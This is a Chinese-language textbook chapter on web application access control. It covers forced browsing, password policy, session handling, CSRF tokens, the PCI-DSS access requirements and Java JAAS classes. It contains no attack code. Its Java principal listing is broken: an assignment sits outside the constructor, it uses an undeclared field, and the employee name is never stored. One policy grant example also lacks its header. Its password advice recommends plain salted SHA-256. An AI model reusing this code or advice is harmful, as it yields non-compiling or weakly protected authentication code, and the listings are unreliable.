强制浏览也是针对易受攻击的 Web 应用程序的常见攻击。Web 应用程序有多个链接和页面，用户无法看到或无法访问，因为它们未被 Web 应用程序引用。攻击者可能能够手动爬取 Web 应用程序中的未受保护链接，并通过应用程序未引用的页面访问信息。例如，Web 应用程序在 https://www.vuln-app.com/site/admin/admin.jsp 处有一个管理页面。该页面是管理仪表板，未在 Web 应用程序中引用。攻击者可以爬取 Web 应用程序的所有目录和文件，并发现这个未受保护的页面，该页面包含敏感信息，从而导致安全漏洞。强制浏览是由未受保护的链接和页面造成的，这些页面未通过访问控制保护，也未通过强授权定义。

强制浏览的另一个示例是，当某些页面和链接的授权是通过 JavaScript 等客户端机制强制执行时。用户可以禁用 JavaScript 或使用 Web 应用程序代理来轻松访问受限链接，并在 Web 应用程序上执行未经授权的操作。

#### 7.2.2 用户凭据——用户名和密码

使用用户名和密码进行身份验证在任何应用程序中都无处不在。从桌面应用程序、网络管理应用程序、操作系统到 Web 应用程序的大多数应用程序都广泛依赖用户名/用户 ID 和密码来验证用户进入系统。用户名和密码有时也与其他身份验证因素（如安全令牌或生物识别）结合使用。

用户名或用户 ID 是系统中分配给每个用户的唯一标识。用户名/用户 ID 对于识别至关重要，因为通过提供用户名/用户 ID，用户向系统证明其身份，并且该用户已作为合法用户存在于系统中。密码是身份验证机制，在输入正确密码后，系统理解特定用户（已使用用户名识别自己）也提供了证据，证明他/她确实是他/她声称的用户，因为他/她向系统提供了只有用户才能拥有的信息。然而，在为 Web 应用程序开发强身份验证系统时，还需要牢记几个其他注意事项。它们如下：

- 必须为 Web 应用程序的每个用户提供唯一用户名。需要唯一用户名来建立执行特定操作的用户的身份。如果人们共享用户名和密码凭据，则无法将违规行为追溯到特定个人（缺乏问责制）。识别用户操作或将异常和违规行为追溯到特定个人的唯一方法是为系统的所有用户创建用户凭据。在 Web 应用程序的管理用户情况下，这尤其危险，因为他们可以访问敏感信息，并且由于共享用户凭据而不必对其行为负责。应实现 Web 应用程序，以确保不允许共享用户凭据，并且用户适当地绑定到其角色，以确保适当的授权控制。

- 所有用户的密码都需要具有一定的强度和复杂性。可以看出，弱密码容易被黑客猜测，或者通过对 Web 应用程序采用暴力破解技术来访问用户账户。可以看出，几个用户的密码容易被猜测，例如 123456、jesus、admin 或 password，这些密码很容易被试图入侵我们用户账户的攻击者猜测。短密码或非复杂密码也更容易受到密码破解。Web 应用程序的理想密码强度是八个字符长度，由大写和小写字母、数字字符以及特殊字符组成。必须开发 Web 应用程序，以强制执行应用程序所有用户的密码强度和复杂性要求。建议不要将密码复杂性要求硬编码到 Web 应用程序中，因为这会使用户和管理员在必要时更改参数变得不灵活。密码复杂性要求以及其他密码管理参数可以包含在单独的文件中，或作为管理界面的一部分，该界面可以由应用程序的管理员自定义。

- 当 Web 应用程序将密码存储在数据库或文件中时，应对其进行保护。第 8 章广泛介绍了敏感信息的保护技术。密码可以根据安全要求进行加密或哈希处理。如果密码被加密，则必须遵循以下做法：
  - 必须使用强加密算法来加密和解密密码。
  - 加密和解密密钥应为强密钥。密钥的理想实现是从密钥管理应用程序或 API 生成强密钥。
  - 需要遵循密钥管理实践，以确保密钥用于保护密码等敏感信息。加密密钥需要防止受到任何



未经授权的披露，密钥也应定期更换，以为加密密钥提供额外的安全措施。

- Web应用中对密码进行哈希处理也是一种常见做法。在对密码进行哈希处理时，需要遵循以下最佳实践：
  - 对密码进行哈希处理时需要使用强哈希算法。建议使用SHA-256或类似算法对密码进行哈希处理。
  - 还需要使用强盐值，为哈希后的密码增加更高程度的随机性。

- 密码过期是Web应用的另一项重要安全考量。密码过期是一种开发出来的流程，旨在防止密码随时间泄露的可能性。在多种情况下，用户并未意识到其系统已被攻破，因此持有用户密码的攻击者可能会悄悄访问用户账户，并持续访问敏感信息，对组织造成更大损害。密码需要定期更换，并在怀疑用户账户被攻破时更换。管理用户需了解信息的重要性和组织的安全策略。Web应用普通用户的密码过期取决于Web应用的性质。例如，互联网论坛Web应用的用户根本无需更改密码，因为应用中包含的信息敏感性不高。另一方面，电子商务应用和银行应用的用户必须被要求每季度或每半年更改一次密码。还建议应用在密码更改日期临近时通知用户。这样可以确保用户不会因应用突然要求更改密码而感到措手不及。与密码强度参数类似，最好不要在Web应用中硬编码密码过期参数。应制定措施，确保这些参数可以从Web应用部署提供的一组默认值中进行编辑。Web应用必须为特定密码的使用提供最长时间，过期后必须对应用的所有用户强制执行密码更改。

- 在当今Web应用攻击的世界中，密码锁定已成为一项要求。暴力破解是一种流行的攻击技术，攻击者不断尝试各种密码组合以试图访问用户账户。密码锁定旨在特定数量的无效尝试后锁定特定用户。这防止攻击者不断尝试暴力破解技术以获取用户密码。用户在访问账户前需要能够向管理员证明其身份。实现密码重置的理想做法是强制用户回答用户设置的密码问题。这些问题成功回答后，应用必须为用户生成新密码，并通过电子邮件或短信等带外机制将该密码发送给用户。根据所涉应用的重要性，可能不止一个密码问题。应用还应强制用户在首次使用所述密码登录时更改系统生成的密码（作为密码重置提供）。

- 密码答案是Web应用密码管理的一个重要方面。Web应用中实现密码答案是为了发起密码重置，或在用户不记得登录其账户的密码时使用。应用提示用户输入密码问题以及在密码重置时用户能够记住的这些问题的答案。重要的是问题应具有个人性质。例如，“你最喜欢的餐厅叫什么名字？”可能比“你高中叫什么名字？”更适合作为密码重置问题，因为后者可能是一个更广为人知的事实。存储时，密码问题和密码答案也应加密或哈希处理，所有适用于存储密码的密钥管理和哈希最佳实践也应适用于密码答案。

密码历史也是一项安全功能，其构建目标与密码过期相同。密码历史是一项功能，在更改密码时，用户不能使用之前使用过的相同密码。例如，Bob需要更改密码以访问其银行应用。银行应用强制执行四个密码的密码历史。Bob最后四个密码是DjAck@*321、InDiAnAjOeN^s321、stgRws@rfs1985、bLAdeRuNNer@121。由于银行应用强制执行四个密码的密码历史，Bob在此时被提示更改密码时不得使用他之前使用过的相同密码。密码历史强制执行的原因与密码过期相同。假设密码会随时间泄露，使用相同密码可能导致访问控制被攻破。

Web应用的“记住我”密码功能也是一种可能的安全漏洞，攻者可利用该漏洞攻破用户账户。“记住我”功能用于识别从个人计算机访问Web应用的回访用户。如果用户勾选了“记住我”功能，应用不会要求用户反复输入其凭据。然而，某些不安全的做法已引发针对该功能的多种攻击。首先，密码不应在浏览器中缓存。这是一种危险的做法，尤其是在公共计算机上，因为攻击者可以轻松访问缓存并获取存储在缓存中的用户密码。HTML中的密码字段应始终设置为AUTOCOMPLETE off，以确保密码不会记录在浏览器缓存中。关于“记住我”功能的另一个关注点是，应用会在用户系统中存储一个cookie。在存在漏洞的Web应用中，cookie会以明文形式存储密码，从而使攻击者极其容易访问应用存储的cookie并获取用户密码。如果为“记住我”功能在cookie中存储密码，必须确保密码使用强哈希进行哈希处理。此实现中部署的哈希做法与应采用于安全存储密码的做法相同。银行应用和股票交易应用等高度关键的应用不应具有“记住我”功能。

#### 7.2.3 会话—为Web应用维护安全状态

会话管理是Web应用的一个重要方面。会话标识符用于跟踪Web应用中的用户活动。不当的会话管理也导致了针对Web应用访问控制的一些强大攻击，进而导致影响Web应用敏感信息的安全漏洞。需要采用多种做法来为Web应用开发安全的会话管理能力：

- 会话标识符的强度是安全会话管理的关键考量。不安全的会话标识符导致了会话劫持攻击，攻击者通过篡改会话标识符对Web应用会话进行暴力破解。服务器生成的会话标识符应在加密上足够强且随机，以确保攻击者无法在应用生成的会话ID中发现模式，从而访问其他用户会话。

- 会话固定攻击依赖于这样一个事实：多个Web应用在用户登录应用时不会使先前创建的会话失效。重要的是，在为登录应用的用户创建新会话标识符之前，应用创建的任何现有会话都应被使失效并销毁。

- 通过加密通道传输密码和信用卡信息等敏感信息非常重要。会话标识符也不例外。当用户通过加密的HTTP连接（HTTPS）成功登录应用时，应将会话标识符发送给用户。对于中等和高关键性应用，重要的是整个会话期间执行的所有用户操作都应加密。

- 验证会话标识符的某些属性以确保会话标识符可信任非常重要。例如，用户会话设置为在以下日期过期：; expires=Fri, 13-Nov-2009 15:35:19 GMT。攻击者可能会通过设置类似 ; expires=Fri, 13-Nov-2011 15:35:19 GMT 的日期来篡改cookie的属性。这将确保攻击者可以使用相同的cookie并将其重新提交给应用，以在所述日期前访问会话。服务器还应验证cookie的其他属性，如路径属性、域属性和安全属性，以确保会话标识符和cookie信息的完整性不受损害。输入验证在第10章中有详细介绍。HTTPOnly也是cookie的一个重要特性。必须为应用发出的cookie设置HTTPOnly标记。这将防止客户端代码访问cookie。客户端代码访问cookie可能导致跨站脚本攻击的传播。

- 会话超时是会话管理的重要方面。Web应用应根据用户在应用上闲置的分钟数实现会话超时。例如，Bob在公共计算机上登录其银行应用，登录期间他接到母亲的电话，于是起身走到办公室外通话。通话时间很长，Bob超过30分钟未返回计算机。与此同时，Scott碰巧走过Bob的隔间，注意到Bob的电子银行应用在浏览器中打开。他决定剥夺Bob的一些钱，走到计算机前将1000美元转账到自己的银行账户。Bob在漫长的电话后回来，继续在银行应用上进行活动。当月晚些时候，Bob震惊地发现其账户被扣款1000美元。Web应用应配置为具有闲置会话超时。应用应测量最后活动时间，并在经过规定数量的闲置分钟后将用户登出。OWASP建议银行和股票交易应用等高度关键应用的会话超时为5分钟，电子商务和电子邮件等中等关键性应用为10分钟，互联网论坛应用或社交网络网站等低关键性应用为20分钟。

- 某些关键应用具有不同的特权状态。例如，如果用户登录银行应用，他/她可能拥有更高特权以执行某些活动，如在不同银行账户之间转账。特权状态的另一个示例是电子商务应用的管理员，他需要编辑通过Web应用销售的商品的库存项（产品）详细信息。Web应用应强制执行



用户重新身份验证以在 Web 应用程序上执行某些特权操作。在发生此类重新身份验证时，必须重新生成会话标识符和令牌。现有会话信息应暂时存储，并转移到在 Web 应用程序上执行这些高特权操作时生成的新会话。

#### 7.2.4 授权—Web 应用程序的有效授权

授权是确保用户只能访问其被允许（授权）查看/编辑/创建/删除的信息或资源的过程。授权是访问控制的关键要素，因为它指定了经过身份验证的用户可以访问 Web 应用程序一部分的关键信息资产。为实现 Web 应用程序的有效授权，应实施以下最佳实践。

构建强大授权机制的第一步是开发访问控制矩阵（第 6 章）。访问控制矩阵定义了用户角色对应用程序中各种关键信息资产的访问类型。访问控制矩阵还应记录用户角色对关键信息资产的访问级别。

授权应从服务器端的集中式资源执行。

资源控制应涵盖用户根据其在应用程序中定义的角色被授权执行的页面和操作。

#### 7.2.5 其他最佳实践

除了为 Web 应用程序构建安全的身份验证、授权和会话管理系统外，在开发 Web 应用程序的安全访问控制机制时，还需要考虑一些其他事项，如下所示：

- 跨站请求伪造（CSRF）是一种针对 Web 应用程序的新颖但具有毁灭性的攻击。它利用易受攻击的 Web 应用程序允许客户端以合法用户的名义发送幻影请求这一事实。攻击者通过网络钓鱼攻击或任何其他社会工程攻击发起 CSRF 攻击，向 Web 应用程序发送请求，从而执行操作或强制 Web 应用程序发生状态变更。防范 CSRF 的理想方式是对每个用户请求使用请求令牌。请求令牌是唯一数字或加密安全字符串，用作隐藏表单字段的值，并包含在用户向应用程序发出的每个请求中。这些令牌必须是用户会话的一个属性，以便能够作为会话的一部分有效跟踪，并通过将会话属性与从隐藏表单字段传递到服务器的值进行比较来验证。

- 传输过程中的安全性是一项重要的安全考量，因为敏感信息会通过 Internet 传输，并易受中间人攻击的影响，攻击者通过嗅探网络流量可以获取传递给 Web 应用程序进行身份验证的用户名、密码和其他敏感信息。传输过程中的信息加密是一项关键安全要求，用于确保应用程序用户免受中间人攻击。传输过程中的加密可以通过使用 SSL/TLS 证书的 HTTPS 来实现。第 8 章深入探讨了传输中信息的加密。

### 7.3 安全合规性和 Web 应用程序访问控制

访问控制是一项基本安全要求，所有安全合规标准和风险管理框架都会详细讨论访问控制。我们已经讨论了安全合规标准对组织日益增长的影响。组织若要继续经营，就必须遵守多项法律和合规要求。某些合规法律和要求非常具体，详细规定了细粒度且具体的要求，而另一些则不具体，其访问控制要求源于风险评估或其他最佳实践。例如，PCI 标准在访问控制要求方面非常具体，而 HIPAA 主张使用风险评估来制定组织的安全控制措施。本节将探讨与访问控制相关的具体要求。

#### 7.3.1 PCI-DSS

PCI-DSS 是支付卡行业数据安全标准。该标准已成为当今世界上最具广泛影响力的合规要求之一，适用于存储、处理或传输持卡人信息的实体。我们在第 5 章中广泛探讨了 PCI-DSS。PCI-DSS 包含 12 项要求，涵盖网络安全、主机安全、应用程序安全和物理安全。访问控制作为标准中第 7 项和第 8 项要求的一部分进行了涵盖。

- 第 7 项要求：基于业务需要知道限制对持卡人信息的访问。
- 第 8 项要求：为每个具有计算机访问权限的人员分配唯一 ID。

##### 7.3.1.1 第 7 项要求：基于业务需要知道限制对持卡人信息的访问

PCI 标准第 7 项要求是基于业务需要知道限制对持卡人信息的访问。该要求详细讨论了最小权限原则和基于角色的访问控制的概念。该要求旨在确保只有需要访问持卡人信息的个人才能访问所述信息。该要求还要求基于职能限制用于访问持卡人信息的用户 ID。该要求还指出，此访问控制系统应实现自动化，而非手动操作，从而需要访问控制由系统驱动，无需任何人工干预。

该要求还指出，系统中所有用户应启用默认拒绝所有设置。启用默认拒绝所有设置是为了确保，除非管理员明确授予对资源的访问权限，否则系统中所有用户均被拒绝访问信息。该要求还主张基于职能分配用户权限，这是基于角色的访问控制的精髓。

##### 7.3.1.2 第 8 项要求：为每个具有计算机访问权限的人员分配唯一 ID

PCI 标准第 8 项要求讨论了访问控制的实施，重点在于身份验证控制。PCI 标准第 8 项要求为处理持卡人信息的组织提供了应实施的访问控制实施的细粒度视图。必须注意的是，尽管该要求指出适用于具有 *计算机访问权限* 的个人，但也适用于有权访问应用程序的个人。PA-DSS（支付应用程序数据安全）是 PCI-DSS 的子集，也指出对于作为卡交易授权和结算功能一部分的应用程序，需要实施相同的要求。该要求规定如下：

- 每个有权访问环境的个人都需要拥有一个唯一 ID，并与唯一 ID 一起持有身份验证因素之一，该因素可以是密码（用户知道的内容）或身份验证令牌（用户持有的内容）。

- 该要求还规定，所有密码在传输和存储过程中都必须使用强加密进行加密。就 Web 应用程序而言，加密传输最常见的实现方式是使用 SSL/TLS，第 8 章对此进行了广泛阐述。密码可以根据组织的要求加密并存储在文件或数据库中。相关加密技术在第 8 章中已有详细介绍。

- 该要求的其余部分专门针对存储/处理或传输持卡人信息的环境中需要遵循的密码策略和实践进行了阐述。标准中提到的相关实践如下：
  - 标准要求首次密码设置为唯一值，用户在首次登录时应更改该值。在密码重置的情况下，也可以复制相同的流程。
  - 应用程序还应便于终止或暂停用户帐户。这对于 Web 应用程序的管理员帐户/企业用户帐户尤其有益，因为它们可以访问大量敏感信息。标准还要求每 90 天删除一次非活动用户帐户。
  - 密码实践是本要求的重要方面。标准要求最小密码长度为七个字符，并包含字母数字字符。标准还规定密码过期期限最长为 90 天，并记住四个历史密码。
  - 密码锁定和重置也作为本要求的一部分包含在内。标准规定，在最多六次无效访问尝试后应锁定用户帐户。标准要求的锁定时长最短为 30 分钟，或直到管理员启用帐户为止。
  - 根据 PCI-DSS，会话空闲时间应设置为最长 15 分钟。

- PCI-DSS 第 6 项要求和 PA-DSS 第 5 项要求还规定了 OWASP Top 10 Web 应用程序安全最佳实践，要求组织的 Web 应用程序受到会话固定和跨站请求伪造等 Web 应用程序攻击的防护。





### 7.4 为 Java Web 应用程序实现安全的身份验证和授权系统

#### 7.4.1 Java 安全概述

在深入探讨 Java 平台的身份验证和授权环境之前，退后几步来定义和描述 Java 平台的整体安全架构是明智之举。

新 Java 平台的安全模型经过十年演变，新安全模型涵盖了应用程序开发安全方面的许多重要概念。它们包括细粒度访问控制、可配置安全策略、可扩展访问控制，以及将安全检查扩展到所有 Java 应用程序（包括小应用程序）。新 Java 平台的整体安全模型如图 7.1 所示。

新 Java 平台的安全架构由许多组件组成。其中最重要的是以下几项——平台安全、密码学和公钥基础设施、安全套接字通信、日志记录以及安全编码实践。新 Java 的整体安全模型如图 7.2 所示。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_171_0.png)

图 7.1 新 Java 平台安全模型。

* 1 Sun Microsystems 不会将日志记录和安全编码实践作为 Java 平台，企业版架构的一部分。但是，我们认为这些组件足够重要，可以在其他考虑因素下作为 Web 应用程序安全的一部分来考虑。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_172_0.png)

图 7.2 新 Java 安全模型的重要组成部分。

不同的 API 和库、服务及模型构成了 Java 安全的整体架构。它们是 Java 密码体系结构 (JCA)、Java 安全套接字扩展 (JSSE)、Java 身份验证和授权服务 (JAAS) 和 Java 日志 API。JCA 处理数据的加密/解密。JSSE 类和接口用于保护网络连接；JAAS 的接口和类用于处理身份验证、授权和访问控制；日志 API 用于处理新 Java 平台的日志记录方面。但是，Java 整体安全方面的安全编码实践组件更多涉及指南、最佳实践和编码文化。

- Java 密码体系结构 (JCA) 为加密、解密、密钥管理及其他与密码学相关的方面定义类和接口。
- Java 安全套接字扩展 (JSSE) 类和接口用于在 Web 应用程序（服务器）和客户端之间创建安全连接。
- Java 日志 API 启用安全应用程序的日志记录方面。
- Java 身份验证和授权服务 (JAAS)，即本章的主题，是为处理 Web 应用程序的身份验证和授权方面而创建的类和接口。

#### 7.4.2 Java 身份验证和授权服务

JAAS 的主要目标是管理权限并对这些权限执行安全检查。JAAS 只是特定于身份验证和授权的类和接口，以及 Java 安全框架其他部分的类和接口的简单组合。但是，JAAS 不处理 Java 安全的其他方面，例如加密/解密、数字签名、日志记录或安全网络连接。

#### 7.4.3 JAAS 核心

JAAS 的核心类和接口可分为以下三类：

- 常用类
- 身份验证类和接口
- 授权类和接口

图 7.3 提供了 JAAS 模块这些核心类和接口的概览。

##### 7.4.3.1 常用类

顾名思义，由身份验证和授权操作共享的类和接口称为常用类。共有三个，分别是主题类、主体类和凭证类。

主题表示请求源，表示人员或服务等实体。主题将与两个主要属性相关联——主体和凭证。在 JAAS 中，这两个属性也由 Java 类表示。我们将首先定义这两个类（和属性），然后再描述主题一词。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_173_0.png)

图 7.3 JAAS 的核心类和接口。

###### 7.4.3.1.1 主体

JAAS 定义了一个名为主体的类，它表示主题的身份。为了完成主体属性的定义，主体类必须实现两个接口——java.security.Principal 接口和 java.io.Serializable 接口。例如，以下代码清单说明了创建员工的主体（名称）：

代码清单：

```java
package sample_principal;
import java.security.Principal;
public class MyPrincipal implements Principal, java.io.Serializable {
private String empName;
public MyPrincipal(String empName) {
if (empName == null) throw new NullPointerException("Name of the Employee cannot be null");
}
this.name = name;
public String getName() {
return empName;
}
public String toString() {
return("MyPrincipal: " + empName);
}
....
....
}
```

###### 7.4.3.1.2 凭证

凭证可以比作安全 Java 应用程序的身份确认部分。例如，用户名和关联密码对可以被视为一组凭证；某人的社会安全号码和关联指纹信息可以被视为另一组凭证信息。Java 世界中的凭证信息分为两个不同的方面——公共凭证和私有凭证。公共凭证表示人员或主题的已知且“公共”方面——姓名、员工 ID 或公钥。另一方面，私有凭证表示公共凭证信息的私有方面——例如，员工姓名的密码、员工公钥的私钥，或某国公民的指纹信息。

因此，公共和私有凭证类不是核心 JAAS 类库的一部分。任何普通 Java 类都可以表示主题的凭证属性。应用程序开发人员需要选择让其凭证类实现与凭证相关的两个接口——javax.security.auth.Refreshable 和 javax.security.auth.Destroyable。上述两个接口允许与对象的凭证方面相关的特殊属性。javax.security.auth.Refreshable 接口提供凭证刷新其内容的功能。同样，javax.security.auth.Destroyable 接口提供销毁凭证内内容的功能。安全 Web 应用程序的开发人员可以根据 Web 应用程序的安全要求，选择让其凭证类实现与凭证相关的适当两个接口——javax.security.auth.Refreshable 和 javax.security.auth.Destroyable。

javax.security.auth.Refreshable 接口提供凭证刷新自身的功能。例如，具有特定时效寿命的凭证可以实现此接口，以允许调用者刷新其有效期。实现的 refresh() 方法适当地更新或延长凭证信息的有效性（当然受某些固有授权实现条件的限制）。

同样，javax.security.auth.Destroyable 接口提供销毁凭证对象内内容的功能。实现的 destroy() 方法清除与此凭证对象关联的信息（同样，受某些固有授权实现条件的限制）。

###### 7.4.3.1.3 主题

JAAS 定义了主题一词和一个名为主题的类，它表示“请求”的源。在定义了主体和凭证后，现在更容易理解主题一词。主题表示任何实体，例如 Web 或企业应用程序中的人员或服务。一旦主题经过身份验证，主题将填充与请求相关的关联主体和凭证，如图 7.4 所示。

主题通常由一组称为主体和凭证的属性表示。主题可能表示许多主体。例如，假设一个人可以通过两种类型来识别——他的/她的姓名和他的/她的 SSN。在这种情况下，我们有两个主体用于考虑中的主题——一个名称主体（例如，Uma Thurman）和 SSN 主体（例如，123-45-6789）。这些主体的组合有助于将一个主题与其他主题区分开来。同样，主题也可能拥有称为凭证的安全相关属性。例如，需要特殊保护的敏感凭证（如图 7.3 中所示的私有加密密钥）可以存储在私有凭证集中。旨在共享的凭证属性，例如公钥证书，存储在公共凭证集中。JAAS 模块允许为访问和修改不同凭证集提供不同的“权限”。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_175_0.png)

图 7.4 主题类的 Java 表示。





## 表 7.1 Subject 类的关键构造函数和方法

| Task | Method/Constructor | Remarks |
| --- | --- | --- |
| 创建 | public Subject(); public Subject(boolean readOnly, Set principals, Set pubCredentials, Set privCredentials) | 用于创建不同类型的主体类对象的构造函数 |
| 主体相关操作 | public Set getPrincipals(); public Set getPrincipals(Class c) | 返回与主体关联的主体集合 |
| 凭据相关操作 | public Set getPublicCredentials(); public Set getPrivateCredentials(); public Set getPublicCredentials(Class c); public Set getPrivateCredentials(); public Set getPrivateCredentials(Class c) | 返回一组公共凭据 返回一组私有凭据 |
| 主体的读/写操作 | public void setReadOnly() | 此操作将主体设置为只读对象 |
| | public boolean isReadOnly() | 返回给定主体是否为只读的布尔值（true/false） |

可以使用合适的构造函数创建 Subject，该类提供了一系列用于处理属性的方法。getter 方法有助于获取与属性相关的信息，例如主体、公共凭据和私有凭据。

表 7.1 列出了与 subject 类相关的一些关键构造函数和方法。

##### 7.4.3.2 身份验证类和接口

有两个类和两个接口有助于创建任何应用程序的身份验证模块。它们是 LoginContext 类、LoginModule 接口、CallBackHandler 接口和 Callback 接口。

**LoginContext**—javax.security.auth.login.LoginContext 类是 JAAS 中最重要的类，它提供用于验证主体的基本方法，并为开发独立于底层身份验证技术的应用程序铺平了道路。LoginContext 对象访问配置对象，以获取有关为特定应用程序配置的身份验证服务（或 LoginModule(s)）的信息。因此，可以为应用程序插入不同的 LoginModule，而无需修改应用程序代码。

**Configuration**—这是一个用于表示应用程序下 LoginModules 配置的抽象类。`javax.security.auth.login.Configuration` 指定应为特定应用程序使用哪些 LoginModules 以及应以什么顺序调用 LoginModules。此抽象类需要被子类化，以提供读取和加载实际配置对象的实现。

**LoginModule**—JAAS 中的 `javax.security.auth.LoginModule` 接口是一个非常有用的接口，它允许开发人员实现可以插入到应用程序下的不同种类的身份验证技术。例如，一种 LoginModule 可以执行基于用户名/密码对的身份验证。其他 LoginModule 可以与生物识别设备、智能卡或其他身份验证技术等硬件设备进行接口交互。

**CallbackHandler**—在业务流程执行期间，LoginModule 可能需要与主体通信以获取身份验证信息。在这种情况下，LoginModule 使用 `javax.security.auth.callback.CallbackHandler` 为此目的。实现 CallbackHandler 接口的应用程序将其传递给 LoginContext 对象，后者将其直接转发到底层 LoginModule。LoginModule 基本上使用 CallbackHandler 从不同主体收集输入（例如智能卡的密码或 PIN 码）或向主体提供信息（例如状态）。

**Callback**—`javax.security.auth.callback` 接口及其多个实现作为 callback 包的一部分提供。LoginModule 可以将回调数组直接传递给 CallbackHandler 的 handle 方法。

CallbackHandler 和 callback 使 LoginModule 能够从用户或系统获取所有必要的身份验证信息，以获取主体的凭据信息。JAAS 环境在 `javax.security.auth.callback` 包中提供七个内置回调，例如 `ChoiceCallback`、`ConfirmationCallback`、`LocaleCallback`、`NameCallback`、`PasswordCallback`、`TextInputCallback` 和 `TextOutputCallback`。同样，JAAS 环境在 `com.sun.security.auth.callback` 包中提供两个 CallbackHandler，即 `DialogCallbackHandler` 和 `TextCallbackHandler`。根据所涉 Web 应用程序的身份验证场景需求，使用 CallbackHandler 和 callback 来实现身份验证过程。

现在可以使用图 7.5 来最好地解释身份验证过程。

任何典型的 Web 应用程序都使用 LoginContext 作为验证主体的主要类。LoginContext 类从文本文件加载配置信息，这反过来使 LoginContext 在身份验证操作期间能够使用哪些 LoginModule。

LoginModule 是特定身份验证机制的接口。新的 Java SE 开发工具包附带一组可直接使用的 LoginModule，包括以下内容—

- **JndiLoginModule**—此模块针对在 Java Naming and Directory Interface (JNDI) 下配置的目录服务进行验证。
- **UnixLoginModule**—此模块使用当前用户的底层 Unix 操作环境的安全信息进行身份验证。
- **Krb5LoginModule**—此模块使用 Kerberos 协议进行身份验证。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_178_0.png)

## 图 7.5 使用 JAAS 进行身份验证的过程。

- NTLoginModule—此模块使用当前用户的底层 Microsoft NT 操作环境的安全信息进行身份验证。

LoginModule 接口有五个方法—initialize()、login()、commit()、abort() 和 logout()。开发人员需要根据 Web 应用程序身份验证部分的需求适当实现这些模块。

- initialize()—此方法在构造 LoginModule 后调用。
- login()—此方法执行身份验证。
- commit()—LoginContext 在接受为此应用程序定义的所有 LoginModule 的结果后调用此方法。在此阶段，将主体和凭据分配给主体。
- abort()—当此应用程序的任何 LoginModule 失败时调用此方法。调用此方法时，不会将任何主体或凭据分配给主体。
- logout()—调用此方法会删除与所考虑的主体关联的主体和凭据。

##### 7.4.3.3 授权类和接口

JAAS 模块中有三个特定于授权的类/接口。它们是 Policy 抽象类以及 AuthPermission 和 PrivateCredentialPermission 类。我们将首先描述这些类和接口的功能：

Policy—java.security.Policy 类是 JAAS 模块中的一个抽象类，用于表示系统范围的“访问控制策略”。根据应用程序要求，开发人员需要根据应用程序的安全需求扩展此类以进行适当实现。Sun 微系统将 Java SE 软件开发工具包与策略抽象类的基于文件的子类实现示例文件打包在一起，以支持“策略文件”中的基于 principal 的“grant”条目。

AuthPermission—javax.security.auth.AuthPermission 类基本上封装了 JAAS 所需的基本“权限”。AuthPermission 对象包含一个名称但没有操作列表；你要么拥有该命名权限，要么没有。

PrivateCredentialPermission—javax.security.auth.PrivateCredentialPermission 类保护对主体私有凭据的访问。

#### 7.4.4 身份验证过程

主体的身份验证过程涉及以下步骤：

- 应用程序实例化一个 LoginContext 对象。
- LoginContext 对象查询配置对象，以加载为给定应用程序配置的所有 LoginModule。
- 接下来，应用程序调用 LoginContext 的 login 方法。
- login 方法现在调用所有已加载的 LoginModule。每个 LoginModule 尝试验证主体。身份验证成功后，LoginModule 将相关的主体和凭据与表示正在验证的主体的 subject 对象关联。
- LoginContext 然后将主体的身份验证状态返回给应用程序。
- 如果身份验证成功，应用程序从 LoginContext 中检索主体。

#### 7.4.5 授权过程

为了以适当的方式进行授权，需要确保以下内容：

- 必须对主体进行身份验证，如前面所述的 LoginContext 部分中所述。
- 然后必须将身份验证的结果所得的主体与访问控制上下文关联，如前面所述的主体部分中所述。
- 必须在安全策略中配置基于 principal 的条目。

主体经过身份验证后，需要访问策略文件以执行授权或权限检查。主体获得授权的方式包含三个简单步骤：

- 成功登录后，从 LoginContext 中获取主体。
- 主体使用名为 doAsPrivileged 的静态方法来代表主体执行受保护的代码块。
- 主体使用的代码块由 PrivilegedAction 实现实现。





除了这部分授权编码内容之外，还可以通过向虚拟机传递参数来控制授权，这将基于 JAAS 默认策略文件启动默认策略。

##### 7.4.5.1 授权主体的特权代码块：doAsPrivileged()

doAsPrivileged() 方法用于划定代表特定主体执行的敏感代码块。该方法基本上接受三个参数——subject、PrivilegedAction 和 AccessControlContext。通过将 null 作为最后一个参数传递给此方法，我们允许它仅使用授予主体的权限来执行 PrivilegedAction 代码。因此，主体必须包含至少一个已获准读取策略文件的安全主体（principal）。

PrivilegedAction 的内联实现充当传递给 JAAS 的闭包。它使用授予主体的权限封装要执行的代码。canRead() 方法包含一个授权检查，最终会导致调用如下代码：

```
FilePermission departmentPerm = new FilePermission("company.policy", "read");
AccessController.checkPermission(departmentPerm);
```

在上述代码中，我们执行以下操作：

- 创建一个 FilePermission 实例，表示读取文件“company.policy”的权限。
- 使用 AccessController 查看当前登录的安全主体是否已获准所需权限。

如果相关主体已获准读取文件的权限，则 checkPermission() 方法成功。否则将抛出名为 AccessControlException 的异常。

根据组织策略，授予每个安全主体的权限在策略配置文件中指定。该文件的位置由 VM 参数指定。

下面的两个 grant 条目示例了两种不同的情况。下面的每个 grant 情况都用于不授予（或授予）特定活动的权限。在第一种情况下，普通“user”安全主体未获准任何权限。然而，标识为“sysadmin”安全主体的系统管理员获准读取特定文件。

```
Code List:
grant Principal com.UserPrincipal "user"
{
    // not granted anything permissions
};
Code List:
{
    permission java.io.FilePermission "/usr/org/admin/sysadmin/sysadmin.policy", "read";
};
```

### 7.5 总结

访问控制机制是 Web 应用程序的边界保护机制。访问控制主要由身份验证、授权和访问控制组成。在本章中，我们深入探讨了身份验证、授权和访问控制的概念，从而将这些要素结合起来定义访问控制。我们通过理解身份验证因素来探索身份验证的复杂性。我们还关注了授权和访问控制的概念。随后，我们探讨了访问控制模型，并定义了自主访问控制、强制访问控制和基于角色的访问控制。接下来，介绍了针对访问控制的一些 Web 应用程序攻击。会话固定、强制浏览等针对 Web 应用程序访问控制的各种攻击已通过示例加以突出。探讨了 Web 应用程序强制身份验证、授权、会话管理和密码管理的最佳实践，还详细讨论了与访问控制相关的安全合规要求。本章第二部分深入探讨了为 Java Web 应用程序实现强大访问控制机制的方法。在概述 Java 安全模型后，根据 Java 身份验证和授权服务（JAAS）讨论了关键的身份验证和授权类及方法。各种身份验证和授权类、接口和方法已详细讨论并举例说明。

## 第 8 章

## 应用程序数据保护技术

